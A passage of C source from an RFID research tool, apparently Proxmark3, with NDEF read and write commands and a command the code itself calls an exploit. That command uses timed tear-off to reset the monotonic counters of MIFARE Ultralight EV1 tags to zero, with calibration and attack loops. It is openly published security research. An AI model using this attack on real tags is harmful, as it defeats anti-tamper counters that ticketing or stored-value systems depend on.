    // major version 0x01. NTAG also reports major 0x01, so the product
    // type must be checked too.
    uint8_t version[8] = {0x00};
    int len = ulev1_getVersion(version, sizeof(version), false);
    DropField();
    if (len >= 5 && version[2] == 0x03 && version[4] == 0x01) {
        return true;
    }

    // fallback to the full tag type detection, "hf mfu info" equivalent
    uint64_t tagtype = GetHF14AMfU_Type();
    return (tagtype & (MFU_TT_UL_EV1 | MFU_TT_UL_EV1_48 | MFU_TT_UL_EV1_128 | MFU_TT_UL_NANO_40)) != 0;
}

static int mfu_cnt_preflight(uint8_t counter, int *counter_val, uint8_t *tearing) {
    iso14a_card_select_t card;
    ul_select(&card);   // wake card

    if (mfu_cnt_is_ev1() == false) {
        PrintAndLogEx(FAILED, "Support only Mifare UL EV1 cards");
        return PM3_ESOFT;
    }

    if (mfu_cnt_repair_tear(counter) == false) {
        uint8_t tear = 0;
        mfu_cnt_check_tearing(counter, &tear);
        char tstr[4];
        mfu_cnt_tearfmt(tear, tstr, sizeof(tstr));
        PrintAndLogEx(FAILED, "Could not repair tear flag ( got 0x%s )", tstr);
        return PM3_ESOFT;
    }

    if (mfu_cnt_check_tearing(counter, tearing) != PM3_SUCCESS) {
        PrintAndLogEx(FAILED, "Card does not support CHECK_TEARING_EVENT");
        return PM3_ESOFT;
    }

    int val = 0;
    if (mfu_cnt_read(counter, &val) != PM3_SUCCESS) {
        PrintAndLogEx(FAILED, "Cannot read initial counter");
        return PM3_ESOFT;
    }
    if (val == MFU_CNT_MAX) {
        PrintAndLogEx(FAILED, "Counter is at maximum ( 0x%06X ), cannot reset", MFU_CNT_MAX);
        return PM3_ESOFT;
    }
    if (val == 0) {
        PrintAndLogEx(FAILED, "Counter is already at minimum ( 0 )");
        return PM3_ESOFT;
    }

    char hexstr[7];
    mfu_cnt_hex(val, hexstr);
    char tstr[4];
    mfu_cnt_tearfmt(*tearing, tstr, sizeof(tstr));
    PrintAndLogEx(INFO, "Counter " _YELLOW_("%u") ": " _YELLOW_("%d") " (0x" _YELLOW_("%s") ") | Tear: 0x%s"
                  , counter
                  , val
                  , hexstr
                  , tstr
                 );

    *counter_val = val;
    return PM3_SUCCESS;
}

static int mfu_cnt_calibrate(uint8_t counter, int *delay_bd_out, int *delay_00_out) {
    int best_bd = -1;

    for (int delay_bd = MFU_CNT_DELAY_BD_MIN; delay_bd < MFU_CNT_DELAY_BD_MAX; delay_bd += MFU_CNT_DELAY_BD_STEP) {
        if (kbd_enter_pressed()) {
            // script: return (best_bd, None) -> caller interrupts or fails silently
            *delay_bd_out = best_bd;
            return PM3_EOPABORTED;
        }

        int initial = 0;
        if (mfu_cnt_read(counter, &initial) != PM3_SUCCESS) {
            mfu_cnt_repair_tear(counter);
            continue;
        }

        mfu_cnt_tear_on(delay_bd);
        mfu_cnt_incr(counter, mfu_cnt_incr_zero);

        uint8_t tear = 0;
        mfu_cnt_check_tearing(counter, &tear);   // 0x00 / 0xBD / 0xFF placeholder
        bool check_tearing = (tear == 0xBD);     // script: tearing == "BD"

        mfu_cnt_incr(counter, mfu_cnt_incr_zero);
        mfu_cnt_incr(counter, mfu_cnt_incr_zero);

        int final_val = 0;
        if (mfu_cnt_read(counter, &final_val) != PM3_SUCCESS) {
            mfu_cnt_repair_tear(counter);
            continue;
        }

        char ihex[7], fhex[7];
        mfu_cnt_hex(initial, ihex);
        mfu_cnt_hex(final_val, fhex);
        char tearstr[16];
        if (check_tearing) {
            snprintf(tearstr, sizeof(tearstr), _GREEN_("BD"));
        } else if (tear == 0x00) {
            snprintf(tearstr, sizeof(tearstr), _RED_("00"));
        } else {
            snprintf(tearstr, sizeof(tearstr), _RED_("?"));
        }
        PrintAndLogEx(NORMAL, "\r[=] Testing delay: " _YELLOW_("%d") " us | Check tearing: %s | Counter: " _YELLOW_("%s") " -> " _YELLOW_("%s") NOLF
                      , delay_bd
                      , tearstr
                      , ihex
                      , fhex
                     );

        if (check_tearing) {
            best_bd = delay_bd;
            if (final_val == initial) {   // stable
                PrintAndLogEx(NORMAL, "");
                PrintAndLogEx(SUCCESS, "Working BD delay: " _GREEN_("%d") " us", delay_bd);
                *delay_bd_out = delay_bd;
                int delay_00 = delay_bd - MFU_CNT_DELAY_00_OFFSET;
                *delay_00_out = (delay_00 < MFU_CNT_DELAY_BD_MIN) ? MFU_CNT_DELAY_BD_MIN : delay_00;
                return PM3_SUCCESS;
            }
        }
    }

    if (best_bd > -1) {
        PrintAndLogEx(NORMAL, "");
        PrintAndLogEx(WARNING, "Counter drift during calibration; using last BD delay: " _GREEN_("%d") " us", best_bd);
        *delay_bd_out = best_bd;
        int delay_00 = best_bd - MFU_CNT_DELAY_00_OFFSET;
        *delay_00_out = (delay_00 < MFU_CNT_DELAY_BD_MIN) ? MFU_CNT_DELAY_BD_MIN : delay_00;
        return PM3_SUCCESS;
    }

    PrintAndLogEx(NORMAL, "");
    PrintAndLogEx(FAILED, "Auto-calibration failed; try manual --DelayBD 2720");
    return PM3_ESOFT;
}

static int mfu_cnt_attack_loop(uint8_t counter, int *delay_bd_out, int *delay_00_out) {
    int delay_bd = *delay_bd_out;
    int delay_00 = *delay_00_out;

    int phase = MFU_CNT_PHASE_DECREMENT;
    uint32_t attempt = 0;
    uint32_t reset_attempts = 0;
    bool delay_locked = false;

    int tune_reference = 0;
    int reset_reference = 0;
    int counter_val = 0;
    if (mfu_cnt_read(counter, &counter_val) == PM3_SUCCESS) {
        tune_reference = counter_val;
        reset_reference = counter_val;
    }

    while (kbd_enter_pressed() == false) {

        if (mfu_cnt_read(counter, &counter_val) != PM3_SUCCESS) {
            mfu_cnt_repair_tear(counter);
            msleep(MFU_CNT_RETRY_SLEEP_MS);
            continue;
        }

        if (counter_val == 0) {
            PrintAndLogEx(NORMAL, "");
            PrintAndLogEx(SUCCESS, "Exploit successful");
            *delay_bd_out = delay_bd;
            *delay_00_out = delay_00;
            return PM3_SUCCESS;
        }

        if (counter_val == MFU_CNT_STUCK_VALUE) {
            mfu_cnt_repair_tear(counter);
            continue;
        }

        if (phase == MFU_CNT_PHASE_DECREMENT) {

            if (counter_val <= MFU_CNT_PREPARE_TARGET) {
                PrintAndLogEx(NORMAL, "");
                PrintAndLogEx(INFO, "Switching to PREPARE phase ( counter <= 0x%06X )", MFU_CNT_PREPARE_TARGET);
                mfu_cnt_incr(counter, mfu_cnt_incr_zero);
                msleep(MFU_CNT_RETRY_SLEEP_MS);
                mfu_cnt_incr(counter, mfu_cnt_incr_zero);
                phase = MFU_CNT_PHASE_PREPARE;
                reset_reference = counter_val;
                continue;
            }

            int initial = counter_val;
            char ihex[7];
            mfu_cnt_hex(initial, ihex);
            mfu_cnt_decrement_step(counter, delay_bd, delay_00);

            if (kbd_enter_pressed()) {
                break;
            }

            int final_val = 0;
            if (mfu_cnt_read(counter, &final_val) != PM3_SUCCESS) {
                continue;
            }

            if (final_val == MFU_CNT_STUCK_VALUE) {
                continue;
            }

            uint8_t tear = 0;
            mfu_cnt_check_tearing(counter, &tear);   // 0x00 / 0xBD / 0xFF placeholder
            char fhex[7];
            char tearstr[4];
            mfu_cnt_tearfmt(tear, tearstr, sizeof(tearstr));
            mfu_cnt_hex(final_val, fhex);

            attempt++;
            PrintAndLogEx(NORMAL, "\r" _RED_("[DEC]") " Att %u | BD/00: %d/%d us | Tear: %s | %s -> %s  " NOLF
                          , attempt
                          , delay_bd
                          , delay_00
                          , tearstr
                          , ihex
                          , fhex
                         );

            if (final_val < initial && final_val != MFU_CNT_STUCK_VALUE) {
                PrintAndLogEx(NORMAL, "");
                PrintAndLogEx(SUCCESS, "Decrement! %s -> %s ( delta %d )", ihex, fhex, initial - final_val);
                // consolidate the drop by normalizing tear flag
                mfu_cnt_normalize_tear(counter);
                delay_locked = true;
                tune_reference = final_val;
                continue;
            }

            // tune the delay depending on the counter movement
            if (final_val > initial) {
                if (delay_locked) {
                    delay_locked = false;
                    tune_reference = final_val;
                } else {
                    int new_delay = mfu_cnt_tune_delay(delay_bd, tune_reference, final_val, false);
                    if (new_delay != delay_bd) {
                        delay_bd = new_delay;
                        // delay_00 is intentionally not changed; only BD is adjusted
                    }
                    tune_reference = final_val;
                }
            } else {
                if (delay_locked == false) {
                    int new_delay = mfu_cnt_tune_delay(delay_bd, tune_reference, final_val, false);
                    if (new_delay != delay_bd) {
                        delay_bd = new_delay;
                    }
                    tune_reference = final_val;
                }
            }

        } else if (phase == MFU_CNT_PHASE_PREPARE) {

            if (counter_val < MFU_CNT_PREPARE_TARGET && counter_val != MFU_CNT_STUCK_VALUE) {
                int diff = MFU_CNT_PREPARE_TARGET - counter_val;
                // INCREASE takes the value little endian (LSB first)
                const uint8_t payload[3] = {
                    (uint8_t)(diff & 0xFF),
                    (uint8_t)((diff >> 8) & 0xFF),
                    (uint8_t)((diff >> 16) & 0xFF)
                };
                PrintAndLogEx(NORMAL, "\r" _YELLOW_("[PREPARE]") " Incrementing by %d to reach 0x%06X..." NOLF
                              , diff
                              , MFU_CNT_PREPARE_TARGET
                             );
                mfu_cnt_incr(counter, payload);
                mfu_cnt_incr(counter, mfu_cnt_incr_zero);
                continue;
            }

            if (counter_val == MFU_CNT_PREPARE_TARGET) {
                PrintAndLogEx(NORMAL, "");
                PrintAndLogEx(INFO, "Counter at 0x%06X, switching to RESET phase", MFU_CNT_PREPARE_TARGET);
                phase = MFU_CNT_PHASE_RESET;
                reset_attempts = 0;
                reset_reference = MFU_CNT_PREPARE_TARGET;
                delay_locked = false;
                continue;
            }

            phase = MFU_CNT_PHASE_DECREMENT;
            continue;

        } else {   // MFU_CNT_PHASE_RESET

            int initial = counter_val;
            char ihex[7];
            mfu_cnt_hex(initial, ihex);
            mfu_cnt_reset_step(counter, delay_bd, delay_00);

            if (kbd_enter_pressed()) {
                break;
            }

            int final_val = 0;
            if (mfu_cnt_read(counter, &final_val) != PM3_SUCCESS) {
                continue;
            }

            if (final_val == MFU_CNT_STUCK_VALUE) {
                continue;
            }

            reset_attempts++;

            char fhex[7];
            mfu_cnt_hex(final_val, fhex);
            PrintAndLogEx(NORMAL, "\r" _GREEN_("[RESET]") " Att %u | BD/00: %d/%d us | %s -> %s  " NOLF
                          , reset_attempts
                          , delay_bd
                          , delay_00
                          , ihex
                          , fhex
                         );

            if (final_val == 0) {
                PrintAndLogEx(NORMAL, "");
                PrintAndLogEx(SUCCESS, "Exploit successful");
                *delay_bd_out = delay_bd;
                *delay_00_out = delay_00;
                return PM3_SUCCESS;
            }

            if (final_val > MFU_CNT_PREPARE_TARGET) {
                PrintAndLogEx(NORMAL, "");
                PrintAndLogEx(INFO, "Counter increased, returning to DECREMENT");
                phase = MFU_CNT_PHASE_DECREMENT;
                tune_reference = final_val;
                delay_locked = false;
                continue;
            }

            if (final_val == initial) {
                int new_delay = mfu_cnt_tune_delay(delay_bd, reset_reference, final_val, false);
                if (new_delay != delay_bd) {
                    delay_bd = new_delay;
                }
                reset_reference = final_val;
            } else if (final_val < initial) {
                PrintAndLogEx(NORMAL, "");
                PrintAndLogEx(SUCCESS, "Reset decrement! %s -> %s ( delta %d )", ihex, fhex, initial - final_val);
                delay_locked = true;
                reset_reference = final_val;
            }
            // else final_val slightly higher but still within range - ignore
        }
    }

    *delay_bd_out = delay_bd;
    *delay_00_out = delay_00;
    return PM3_EOPABORTED;
}

static int CmdHF14AMfuEv1CounterTearoff(const char *Cmd) {

    CLIParserContext *ctx;
    CLIParserInit(&ctx, "hf mfu countertear",
                  "Reset a MIFARE Ultralight EV1 monotonic counter with the tear-off technique\n"
                  "Port of the pyscript mfuev1_counter_reset.py, based on Quarkslab research",
                  "hf mfu countertear -c 0\n"
                  "hf mfu countertear -c 0 -f\n"
                  "hf mfu countertear -c 0 --DelayBD 2720 --Delay00 2705\n"
                 );

    void *argtable[] = {
        arg_param_begin,
        arg_int0("c", "cnt", "<0-2>", "Target this EV1 counter ( 0,1,2 )"),
        arg_lit0("f", "force", "Skip pre-flight checks"),
        arg_int0(NULL, "DelayBD", "<dec>", "Manual BD delay ( us, disables auto-calibration )"),
        arg_int0(NULL, "Delay00", "<dec>", "Manual 00 delay ( us )"),
        arg_param_end
    };
    CLIExecWithReturn(ctx, Cmd, argtable, false);

    int counter = arg_get_int_def(ctx, 1, 0);
    bool force = arg_get_lit(ctx, 2);
    int delay_arg_bd = arg_get_int_def(ctx, 3, -1);
    int delay_arg_00 = arg_get_int_def(ctx, 4, -1);
    CLIParserFree(ctx);

    // validations
    if (counter < 0 || counter > 2) {
        PrintAndLogEx(WARNING, "Counter must 0, 1 or 2");
        return PM3_EINVARG;
    }
    // script does not validate the delays either; out-of-range values are
    // silently rejected by the tear-off hook itself

    uint8_t cnt_no = (uint8_t)counter;

    PrintAndLogEx(NORMAL, "");
    PrintAndLogEx(NORMAL, _CYAN_("Attack against the monotonic counters of MFU EV1 using the tear-off technique."));
    PrintAndLogEx(NORMAL, _CYAN_("Note: If the counter does not reset after a few attempts, increment it to 2^n and retry."));

    int retval = PM3_SUCCESS;
    int delay_bd = -1;
    int delay_00 = 0;

    if (force == false) {
        int cnt_val = 0;
        uint8_t tear = 0;
        if (mfu_cnt_preflight(cnt_no, &cnt_val, &tear) != PM3_SUCCESS) {
            PrintAndLogEx(HINT, "HInt: Try `" _YELLOW_("hf mfu countertear -f") "`");
            retval = PM3_ESOFT;
            goto exit;
        }
    }

    if (delay_arg_bd == -1) {
        // auto calibrate
        int res = mfu_cnt_calibrate(cnt_no, &delay_bd, &delay_00);
        if (res == PM3_EOPABORTED) {
            if (delay_bd > -1) {
                PrintAndLogEx(NORMAL, "");
                PrintAndLogEx(NORMAL, "Aboarted by user");
            }
            // script: stops with no working delay leave silently
            goto exit;
        }
        if (res != PM3_SUCCESS) {
            retval = PM3_ESOFT;
            goto exit;
        }
        if (delay_arg_00 != -1) {
            delay_00 = delay_arg_00;
            PrintAndLogEx(SUCCESS, "Using manual 00 delay: " _GREEN_("%d") " us", delay_00);
        }
    } else {
        delay_bd = delay_arg_bd;
        delay_00 = (delay_arg_00 != -1) ? delay_arg_00 : (delay_bd - MFU_CNT_DELAY_00_OFFSET);
        PrintAndLogEx(SUCCESS, "Using manual BD delay: " _GREEN_("%d") " us", delay_bd);
        if (delay_arg_00 != -1) {
            PrintAndLogEx(SUCCESS, "Using manual 00 delay: " _GREEN_("%d") " us", delay_00);
        }
    }

    if (mfu_cnt_attack_loop(cnt_no, &delay_bd, &delay_00) == PM3_EOPABORTED) {
        PrintAndLogEx(NORMAL, "");
        PrintAndLogEx(NORMAL, "[x] Interrupted by user.");
        goto exit;
    }

exit:
    // deactivate the tear-off hook on any exit path
    mfu_cnt_tear_off();
    return retval;
}

//
// name, identifying bytes,  decode function,  hints text
// identifying bits
// 1. getversion data must match.
// 2. magic bytes in the readable payload


int CmdHF14MfuNDEFRead(const char *Cmd) {

    int ak_len;
    int status;
    uint16_t ndef_size = 0;
    bool has_auth_key = false;
    bool swap_endian = false;

    iso14a_card_select_t card;
    uint8_t data[16] = {0x00};
    uint8_t authenticationkey[16] = {0x00};
    uint8_t *auth_key_ptr = authenticationkey;
    uint8_t pack[4] = {0, 0, 0, 0};

    CLIParserContext *ctx;
    CLIParserInit(&ctx, "hf mfu ndefread",
                  "Prints NFC Data Exchange Format ( NDEF )",
                  "hf mfu ndefread -> shows NDEF data\n"
                  "hf mfu ndefread -k ffffffff -> shows NDEF data with key\n"
                  "hf mfu ndefread -f myfilename -> save raw NDEF to file"
                 );

    void *argtable[] = {
        arg_param_begin,
        arg_str0("k", "key", "<hex>", "Replace default key for NDEF"),
        arg_lit0("l", NULL, "Swap entered key's endianness"),
        arg_str0("f", "file", "<fn>", "Save raw NDEF to file"),
        arg_lit0("v",  "verbose", "Verbose output"),
        arg_lit0(NULL, "schann", "use secure channel. Must have key"),
        arg_param_end
    };
    CLIExecWithReturn(ctx, Cmd, argtable, true);
    CLIGetHexWithReturn(ctx, 1, authenticationkey, &ak_len);
    swap_endian = arg_get_lit(ctx, 2);
    int fnlen = 0;
    char filename[FILE_PATH_SIZE] = {0};
    CLIParamStrToBuf(arg_get_str(ctx, 3), (uint8_t *)filename, FILE_PATH_SIZE, &fnlen);
    bool verbose = arg_get_lit(ctx, 4);
    bool use_schann = arg_get_lit(ctx, 5);
    CLIParserFree(ctx);

    switch (ak_len) {
        case 0:
            break;
        case 4:
        case 16:
            has_auth_key = true;
            break;
        default:
            PrintAndLogEx(WARNING, "ERROR: Key is incorrect length\n");
            return PM3_EINVARG;
    }

    if (use_schann && has_auth_key == false) {
        PrintAndLogEx(WARNING, "Secure channel must be called with key");
        return PM3_EINVARG;
    }

    // Get tag type
    uint64_t tagtype = GetHF14AMfU_Type();
    if (tagtype == MFU_TT_UL_ERROR) {
        PrintAndLogEx(WARNING, "No Ultralight / NTAG based tag found");
        return PM3_ESOFT;
    }

    // Is tag UL/NTAG?

    // Swap endianness
    if (swap_endian) {
        if (ak_len == 16) {
            if (((tagtype & MFU_TT_UL_C) == MFU_TT_UL_C)) {
                auth_key_ptr = SwapEndian64(authenticationkey, ak_len, 8);
            } else if (((tagtype & MFU_TT_UL_AES) == MFU_TT_UL_AES)) {
                auth_key_ptr = SwapEndian64(authenticationkey, ak_len, 16);
            }
        } else if (ak_len == 4) {
            auth_key_ptr = SwapEndian64(authenticationkey, ak_len, 4);
        }
    }

    // Select and Auth
    if (ul_auth_select(&card, tagtype, has_auth_key, auth_key_ptr, pack, sizeof(pack), use_schann) == PM3_ESOFT) return PM3_ESOFT;

    // read pages 0,1,2,3 (should read 4pages)
    status = ul_read(0, data, sizeof(data), use_schann);
    if (status <= 0) {
        DropField();
        PrintAndLogEx(ERR, "Error: tag didn't answer to READ");
        return PM3_ESOFT;
    }

    if (status != 16) {
        DropField();
        PrintAndLogEx(ERR, "Error: tag returned %d bytes, need 16 to read the NDEF Container", status);
        return PM3_ESOFT;
    }

    if (ndef_print_CC(data + 12) == PM3_ESOFT) {
        DropField();
        PrintAndLogEx(ERR, "Error: tag didn't contain a NDEF Container");
        return PM3_ESOFT;
    }

    // size of the NDEF data area
    ndef_size = ndef_get_maxsize(data + 12);
    if (ndef_size == 0) {
        DropField();
        PrintAndLogEx(ERR, "Error: tag announces an empty NDEF data area");
        return PM3_ESOFT;
    }

    // The data area starts at block 4, so cap the announced size to what the
    // identified tag can physically hold. UL_MEMORY_ARRAY holds the last valid
    // block number, hence the +1.
    for (uint8_t idx = 1; idx < ARRAYLEN(UL_TYPES_ARRAY); idx++) {
        if ((tagtype & UL_TYPES_ARRAY[idx]) == UL_TYPES_ARRAY[idx]) {

            int avail = (UL_MEMORY_ARRAY[idx] + 1 - MFU_NDEF_FIRST_BLOCK) * MFU_BLOCK_SIZE;
            if (avail > 0 && ndef_size > avail) {
                PrintAndLogEx(INFO, "NDEF data area ( %u bytes ) is larger than the tag ( %d bytes ), using tag size"
                              , ndef_size
                              , avail
                             );
                ndef_size = avail;
            }
            break;
        }
    }

    // MLEN can announce up to 2040 bytes but the READ command addresses blocks
    // with a single byte, so block 255 is the last one we can ask for.
    if (ndef_size > MFU_NDEF_MAX_BYTES) {
        PrintAndLogEx(INFO, "NDEF data area ( %u bytes ) exceeds the addressable range, using %d bytes"
                      , ndef_size
                      , MFU_NDEF_MAX_BYTES
                     );
        ndef_size = MFU_NDEF_MAX_BYTES;
    }

    // The following read returns 4 blocks (16 bytes) at a time,
    // round the buffer up to a multiple of 16.
    uint16_t readsize = (ndef_size + 15) & ~15U;

    // allocate mem, one extra byte so the buffer is always NUL terminated
    uint8_t *records = calloc(readsize + 1, sizeof(uint8_t));
    if (records == NULL) {
        DropField();
        return PM3_EMALLOC;
    }

    // read NDEF records.
    for (uint16_t i = 0, j = 0; i < readsize; i += 16, j += 4) {
        status = ul_read(MFU_NDEF_FIRST_BLOCK + j, records + i, 16, use_schann);
        if (status <= 0) {
            DropField();
            PrintAndLogEx(ERR, "Error: tag didn't answer to READ");
            free(records);
            return PM3_ESOFT;
        }
    }

    DropField();

    status = NDEFRecordsDecodeAndPrint(records, (size_t)ndef_size, verbose);
    if (status != PM3_SUCCESS) {
        status = NDEFDecodeAndPrint(records, (size_t)ndef_size, verbose);
    }

    // get total NDEF length before save. If fails, we save it all
    size_t n = 0;
    if (NDEFGetTotalLength(records, ndef_size, &n) != PM3_SUCCESS)
        n = ndef_size;

    pm3_save_dump(filename, records, n, jsfNDEF);


    char *jooki = strstr((char *)records, "s.jooki.rocks/s/?s=");
    if (jooki) {
        jooki += 17;
        while (jooki) {
            if ((*jooki) != '=')
                jooki++;
            else  {
                jooki++;
                char s[17] = {0};
                strncpy(s, jooki, 16);
                PrintAndLogEx(HINT, "Hint: Use `" _YELLOW_("hf jooki decode -d %s") "` to decode", s);
                break;
            }
        }
    }
    char *mattel = strstr((char *)records, ".pid.mattel/");
    if (mattel) {
        mattel += 12;
        while (mattel) {
            if ((*mattel) != '/')
                mattel++;
            else  {
                mattel++;
                char b64[33] = {0};
                strncpy(b64, mattel, 32);
                uint8_t arr[24] = {0};
                size_t arrlen = 0;
                mbedtls_base64_decode(arr, sizeof(arr), &arrlen, (const unsigned char *)b64, 32);

                PrintAndLogEx(INFO, "decoded... %s", sprint_hex(arr, arrlen));
                break;
            }
        }
    }

    free(records);
    return status;
}


// Build a NDEF message from the CLI options and write it into the data area of a
// MIFARE Ultralight / NTAG tag.  The tag has to be NDEF formatted already, this
// command never touches the Capability Container in block 3.
int CmdHF14MfuNDEFWrite(const char *Cmd) {

    int ak_len = 0;
    bool has_auth_key = false;
    bool has_pwd = false;
    bool swap_endian = false;

    iso14a_card_select_t card;
    uint8_t data[16] = {0x00};
    uint8_t authenticationkey[16] = {0x00};
    uint8_t *auth_key_ptr = authenticationkey;
    uint8_t pack[4] = {0, 0, 0, 0};

    CLIParserContext *ctx;
    CLIParserInit(&ctx, "hf mfu ndefwrite",
                  "Write NFC Data Exchange Format ( NDEF ) records to a MIFARE Ultralight / NTAG tag.\n"
                  "The tag must already be NDEF formatted, ie carry a Capability Container in block 3.\n"
                  "\n"
                  "Combine several of --uri, --text and --aar to build a multi record message,\n"
                  "records are added in that order.  Alternatively supply raw NDEF bytes with -d\n"
                  "or -f, those get wrapped in a TLV container automatically when they are not\n"
                  "already.  Use `nfc encode` to build such raw bytes offline.\n"
                  "\n"
                  "Note: the tag is re-selected and re-authenticated for every block written,\n"
                  "so a large message takes a while.",
                  "hf mfu ndefwrite --uri https://proxmark.com\n"
                  "hf mfu ndefwrite --uri tel:+123456789\n"
                  "hf mfu ndefwrite --text \"hello world\"\n"
                  "hf mfu ndefwrite --aar com.example.app\n"
                  "hf mfu ndefwrite --uri https://proxmark.com --aar com.example.app\n"
                  "hf mfu ndefwrite --uri https://proxmark.com -k ffffffff\n"
                  "hf mfu ndefwrite -d 0311D1010D550270726F786D61726B2E636F6DFE\n"
                  "hf mfu ndefwrite -f myfilename"
                 );

    void *argtable[] = {
        arg_param_begin,
        arg_str0("k", "key", "<hex>", "Authentication key ( UL-C/UL-AES 16 bytes, EV1/NTAG 4 bytes )"),
        arg_lit0("l", NULL, "Swap entered key endianness"),
        arg_str0(NULL, "uri",  "<str>", "URI record. URL, tel:, mailto:, ..."),
        arg_str0(NULL, "text", "<str>", "Text record"),
        arg_str0(NULL, "lang", "<str>", "language code for the text record ( default: en )"),
        arg_str0(NULL, "aar",  "<str>", "Android Application Record, ie an app package name"),
        arg_str0("d", "data", "<hex>", "Raw NDEF bytes to write"),
        arg_str0("f", "file", "<fn>", "Raw NDEF file to write"),
        arg_lit0("v",  "verbose", "Verbose output"),
        arg_lit0(NULL, "schann", "use secure channel. Must have key"),
        arg_param_end
    };
    CLIExecWithReturn(ctx, Cmd, argtable, true);

    CLIGetHexWithReturn(ctx, 1, authenticationkey, &ak_len);
    swap_endian = arg_get_lit(ctx, 2);

    int urilen = 0;
    char uri[1024] = {0};
    CLIParamStrToBuf(arg_get_str(ctx, 3), (uint8_t *)uri, sizeof(uri), &urilen);

    int textlen = 0;
    char text[1024] = {0};
    CLIParamStrToBuf(arg_get_str(ctx, 4), (uint8_t *)text, sizeof(text), &textlen);

    int langlen = 0;
    char lang[32] = {0};
    CLIParamStrToBuf(arg_get_str(ctx, 5), (uint8_t *)lang, sizeof(lang), &langlen);

    int aarlen = 0;
    char aar[256] = {0};
    CLIParamStrToBuf(arg_get_str(ctx, 6), (uint8_t *)aar, sizeof(aar), &aarlen);

    int rawlen = 0;
    uint8_t raw[MFU_NDEF_MAX_BYTES] = {0};
    CLIGetHexWithReturn(ctx, 7, raw, &rawlen);

    int fnlen = 0;
    char filename[FILE_PATH_SIZE] = {0};
    CLIParamStrToBuf(arg_get_str(ctx, 8), (uint8_t *)filename, FILE_PATH_SIZE, &fnlen);

    bool verbose = arg_get_lit(ctx, 9);
    bool use_schann = arg_get_lit(ctx, 10);
    CLIParserFree(ctx);

    bool has_records = (urilen || textlen || aarlen);
    int sources = (has_records ? 1 : 0) + (rawlen ? 1 : 0) + (fnlen ? 1 : 0);
    if (sources == 0) {
        PrintAndLogEx(ERR, "Nothing to write. See `" _YELLOW_("hf mfu ndefwrite -h") "`");
        return PM3_EINVARG;
    }
    if (sources > 1) {
        PrintAndLogEx(ERR, "Use either the record options, -d or -f, not a mix of them");
        return PM3_EINVARG;
    }

    if ((langlen != 0) && (textlen == 0)) {
        PrintAndLogEx(WARNING, "--lang only applies to a text record, ignoring");
    }

    switch (ak_len) {
        case 0:
            break;
        case 4:
            has_pwd = true;
            break;
        case 16:
            has_auth_key = true;
            break;
        default:
            PrintAndLogEx(WARNING, "ERROR: Key is incorrect length\n");
            return PM3_EINVARG;
    }

    if (use_schann && (has_auth_key == false)) {
        PrintAndLogEx(WARNING, "Secure channel must be called with key");
        return PM3_EINVARG;
    }

    // ------------------------------------------------------------------
    // build the TLV block that goes onto the tag
    // ------------------------------------------------------------------
    uint8_t tlv[MFU_NDEF_MAX_BYTES] = {0};
    size_t tlv_len = 0;
    int res = PM3_SUCCESS;

    if (has_records) {

        uint8_t msg[MFU_NDEF_MAX_BYTES] = {0};
        size_t msg_len = 0;
        res = NDEFEncodeMessageFromStrings(uri, text, lang, aar, msg, sizeof(msg), &msg_len, NULL);
        if (res != PM3_SUCCESS) {
            return res;
        }

        res = NDEFEncodeTLV(msg, msg_len, tlv, sizeof(tlv), &tlv_len);
        if (res != PM3_SUCCESS) {
            PrintAndLogEx(ERR, "Failed to wrap NDEF message in a TLV container");
            return res;
        }

    } else {

        uint8_t *src = raw;
        size_t src_len = (size_t)rawlen;
        uint8_t *dump = NULL;

        if (fnlen) {
            size_t bytes_read = 0;
            res = pm3_load_dump(filename, (void **)&dump, &bytes_read, sizeof(raw));
            if (res != PM3_SUCCESS) {
                return res;
            }
            src = dump;
            src_len = bytes_read;
        }

        if (src_len == 0) {
            PrintAndLogEx(ERR, "No NDEF data supplied");
            free(dump);
            return PM3_EINVARG;
        }

        // is it a TLV block already?
        bool is_tlv = false;
        switch (src[0]) {
            case 0x00:
            case 0x01:
            case 0x02:
            case 0x03:
            case 0xFD:
            case 0xFE:
                is_tlv = true;
                break;
            default:
                break;
        }

        if (is_tlv) {
            if (src_len > sizeof(tlv)) {
                PrintAndLogEx(ERR, "NDEF data too large, %zu bytes", src_len);
                free(dump);
                return PM3_EINVARG;
            }
            memcpy(tlv, src, src_len);
            tlv_len = src_len;
        } else {
            if (verbose) {
                PrintAndLogEx(INFO, "Raw data is not TLV wrapped, adding container");
            }
            res = NDEFEncodeTLV(src, src_len, tlv, sizeof(tlv), &tlv_len);
            if (res != PM3_SUCCESS) {
                PrintAndLogEx(ERR, "Failed to wrap NDEF message in a TLV container");
                free(dump);
                return res;
            }
        }

        free(dump);
    }

    if (verbose) {
        PrintAndLogEx(INFO, "TLV block [%zu]...", tlv_len);
        print_hex_noascii_break(tlv, tlv_len, 32);
    }

    // ------------------------------------------------------------------
    // find the tag and check the message fits
    // ------------------------------------------------------------------
    uint64_t tagtype = GetHF14AMfU_Type();
    if (tagtype == MFU_TT_UL_ERROR) {
        PrintAndLogEx(WARNING, "No Ultralight / NTAG based tag found");
        return PM3_ESOFT;
    }

    ul_print_type(tagtype, 0);

    if (swap_endian) {
        if (ak_len == 16) {
            if (((tagtype & MFU_TT_UL_C) == MFU_TT_UL_C)) {
                auth_key_ptr = SwapEndian64(authenticationkey, ak_len, 8);
            } else if (((tagtype & MFU_TT_UL_AES) == MFU_TT_UL_AES)) {
                auth_key_ptr = SwapEndian64(authenticationkey, ak_len, 16);
            }
        } else if (ak_len == 4) {
            auth_key_ptr = SwapEndian64(authenticationkey, ak_len, 4);
        }
    }

    if (ul_auth_select(&card, tagtype, (has_auth_key || has_pwd), auth_key_ptr, pack, sizeof(pack), use_schann) == PM3_ESOFT) {
        return PM3_ESOFT;
    }

    // read blocks 0..3 to get at the Capability Container
    int status = ul_read(0, data, sizeof(data), use_schann);
    if (status <= 0) {
        DropField();
        PrintAndLogEx(ERR, "Error: tag didnt answer to READ");
        return PM3_ESOFT;
    }

    if (status != 16) {
        DropField();
        PrintAndLogEx(ERR, "Error: tag returned %d bytes, need 16 to read the NDEF Container", status);
        return PM3_ESOFT;
    }

    if (ndef_print_CC(data + 12) == PM3_ESOFT) {
        DropField();
        PrintAndLogEx(ERR, "Error: tag didnt contain a NDEF Container");
        PrintAndLogEx(HINT, "Hint: Tag needs to be NDEF formatted first");
        return PM3_ESOFT;
    }

    // size of the NDEF data area
    uint16_t ndef_size = ndef_get_maxsize(data + 12);
    if (ndef_size == 0) {
        DropField();
        PrintAndLogEx(ERR, "Error: tag announces an empty NDEF data area");
        return PM3_ESOFT;
    }

    // The data area starts at block 4, so cap the announced size to what the
    // identified tag can physically hold. UL_MEMORY_ARRAY holds the last valid
    // block number, hence the +1.
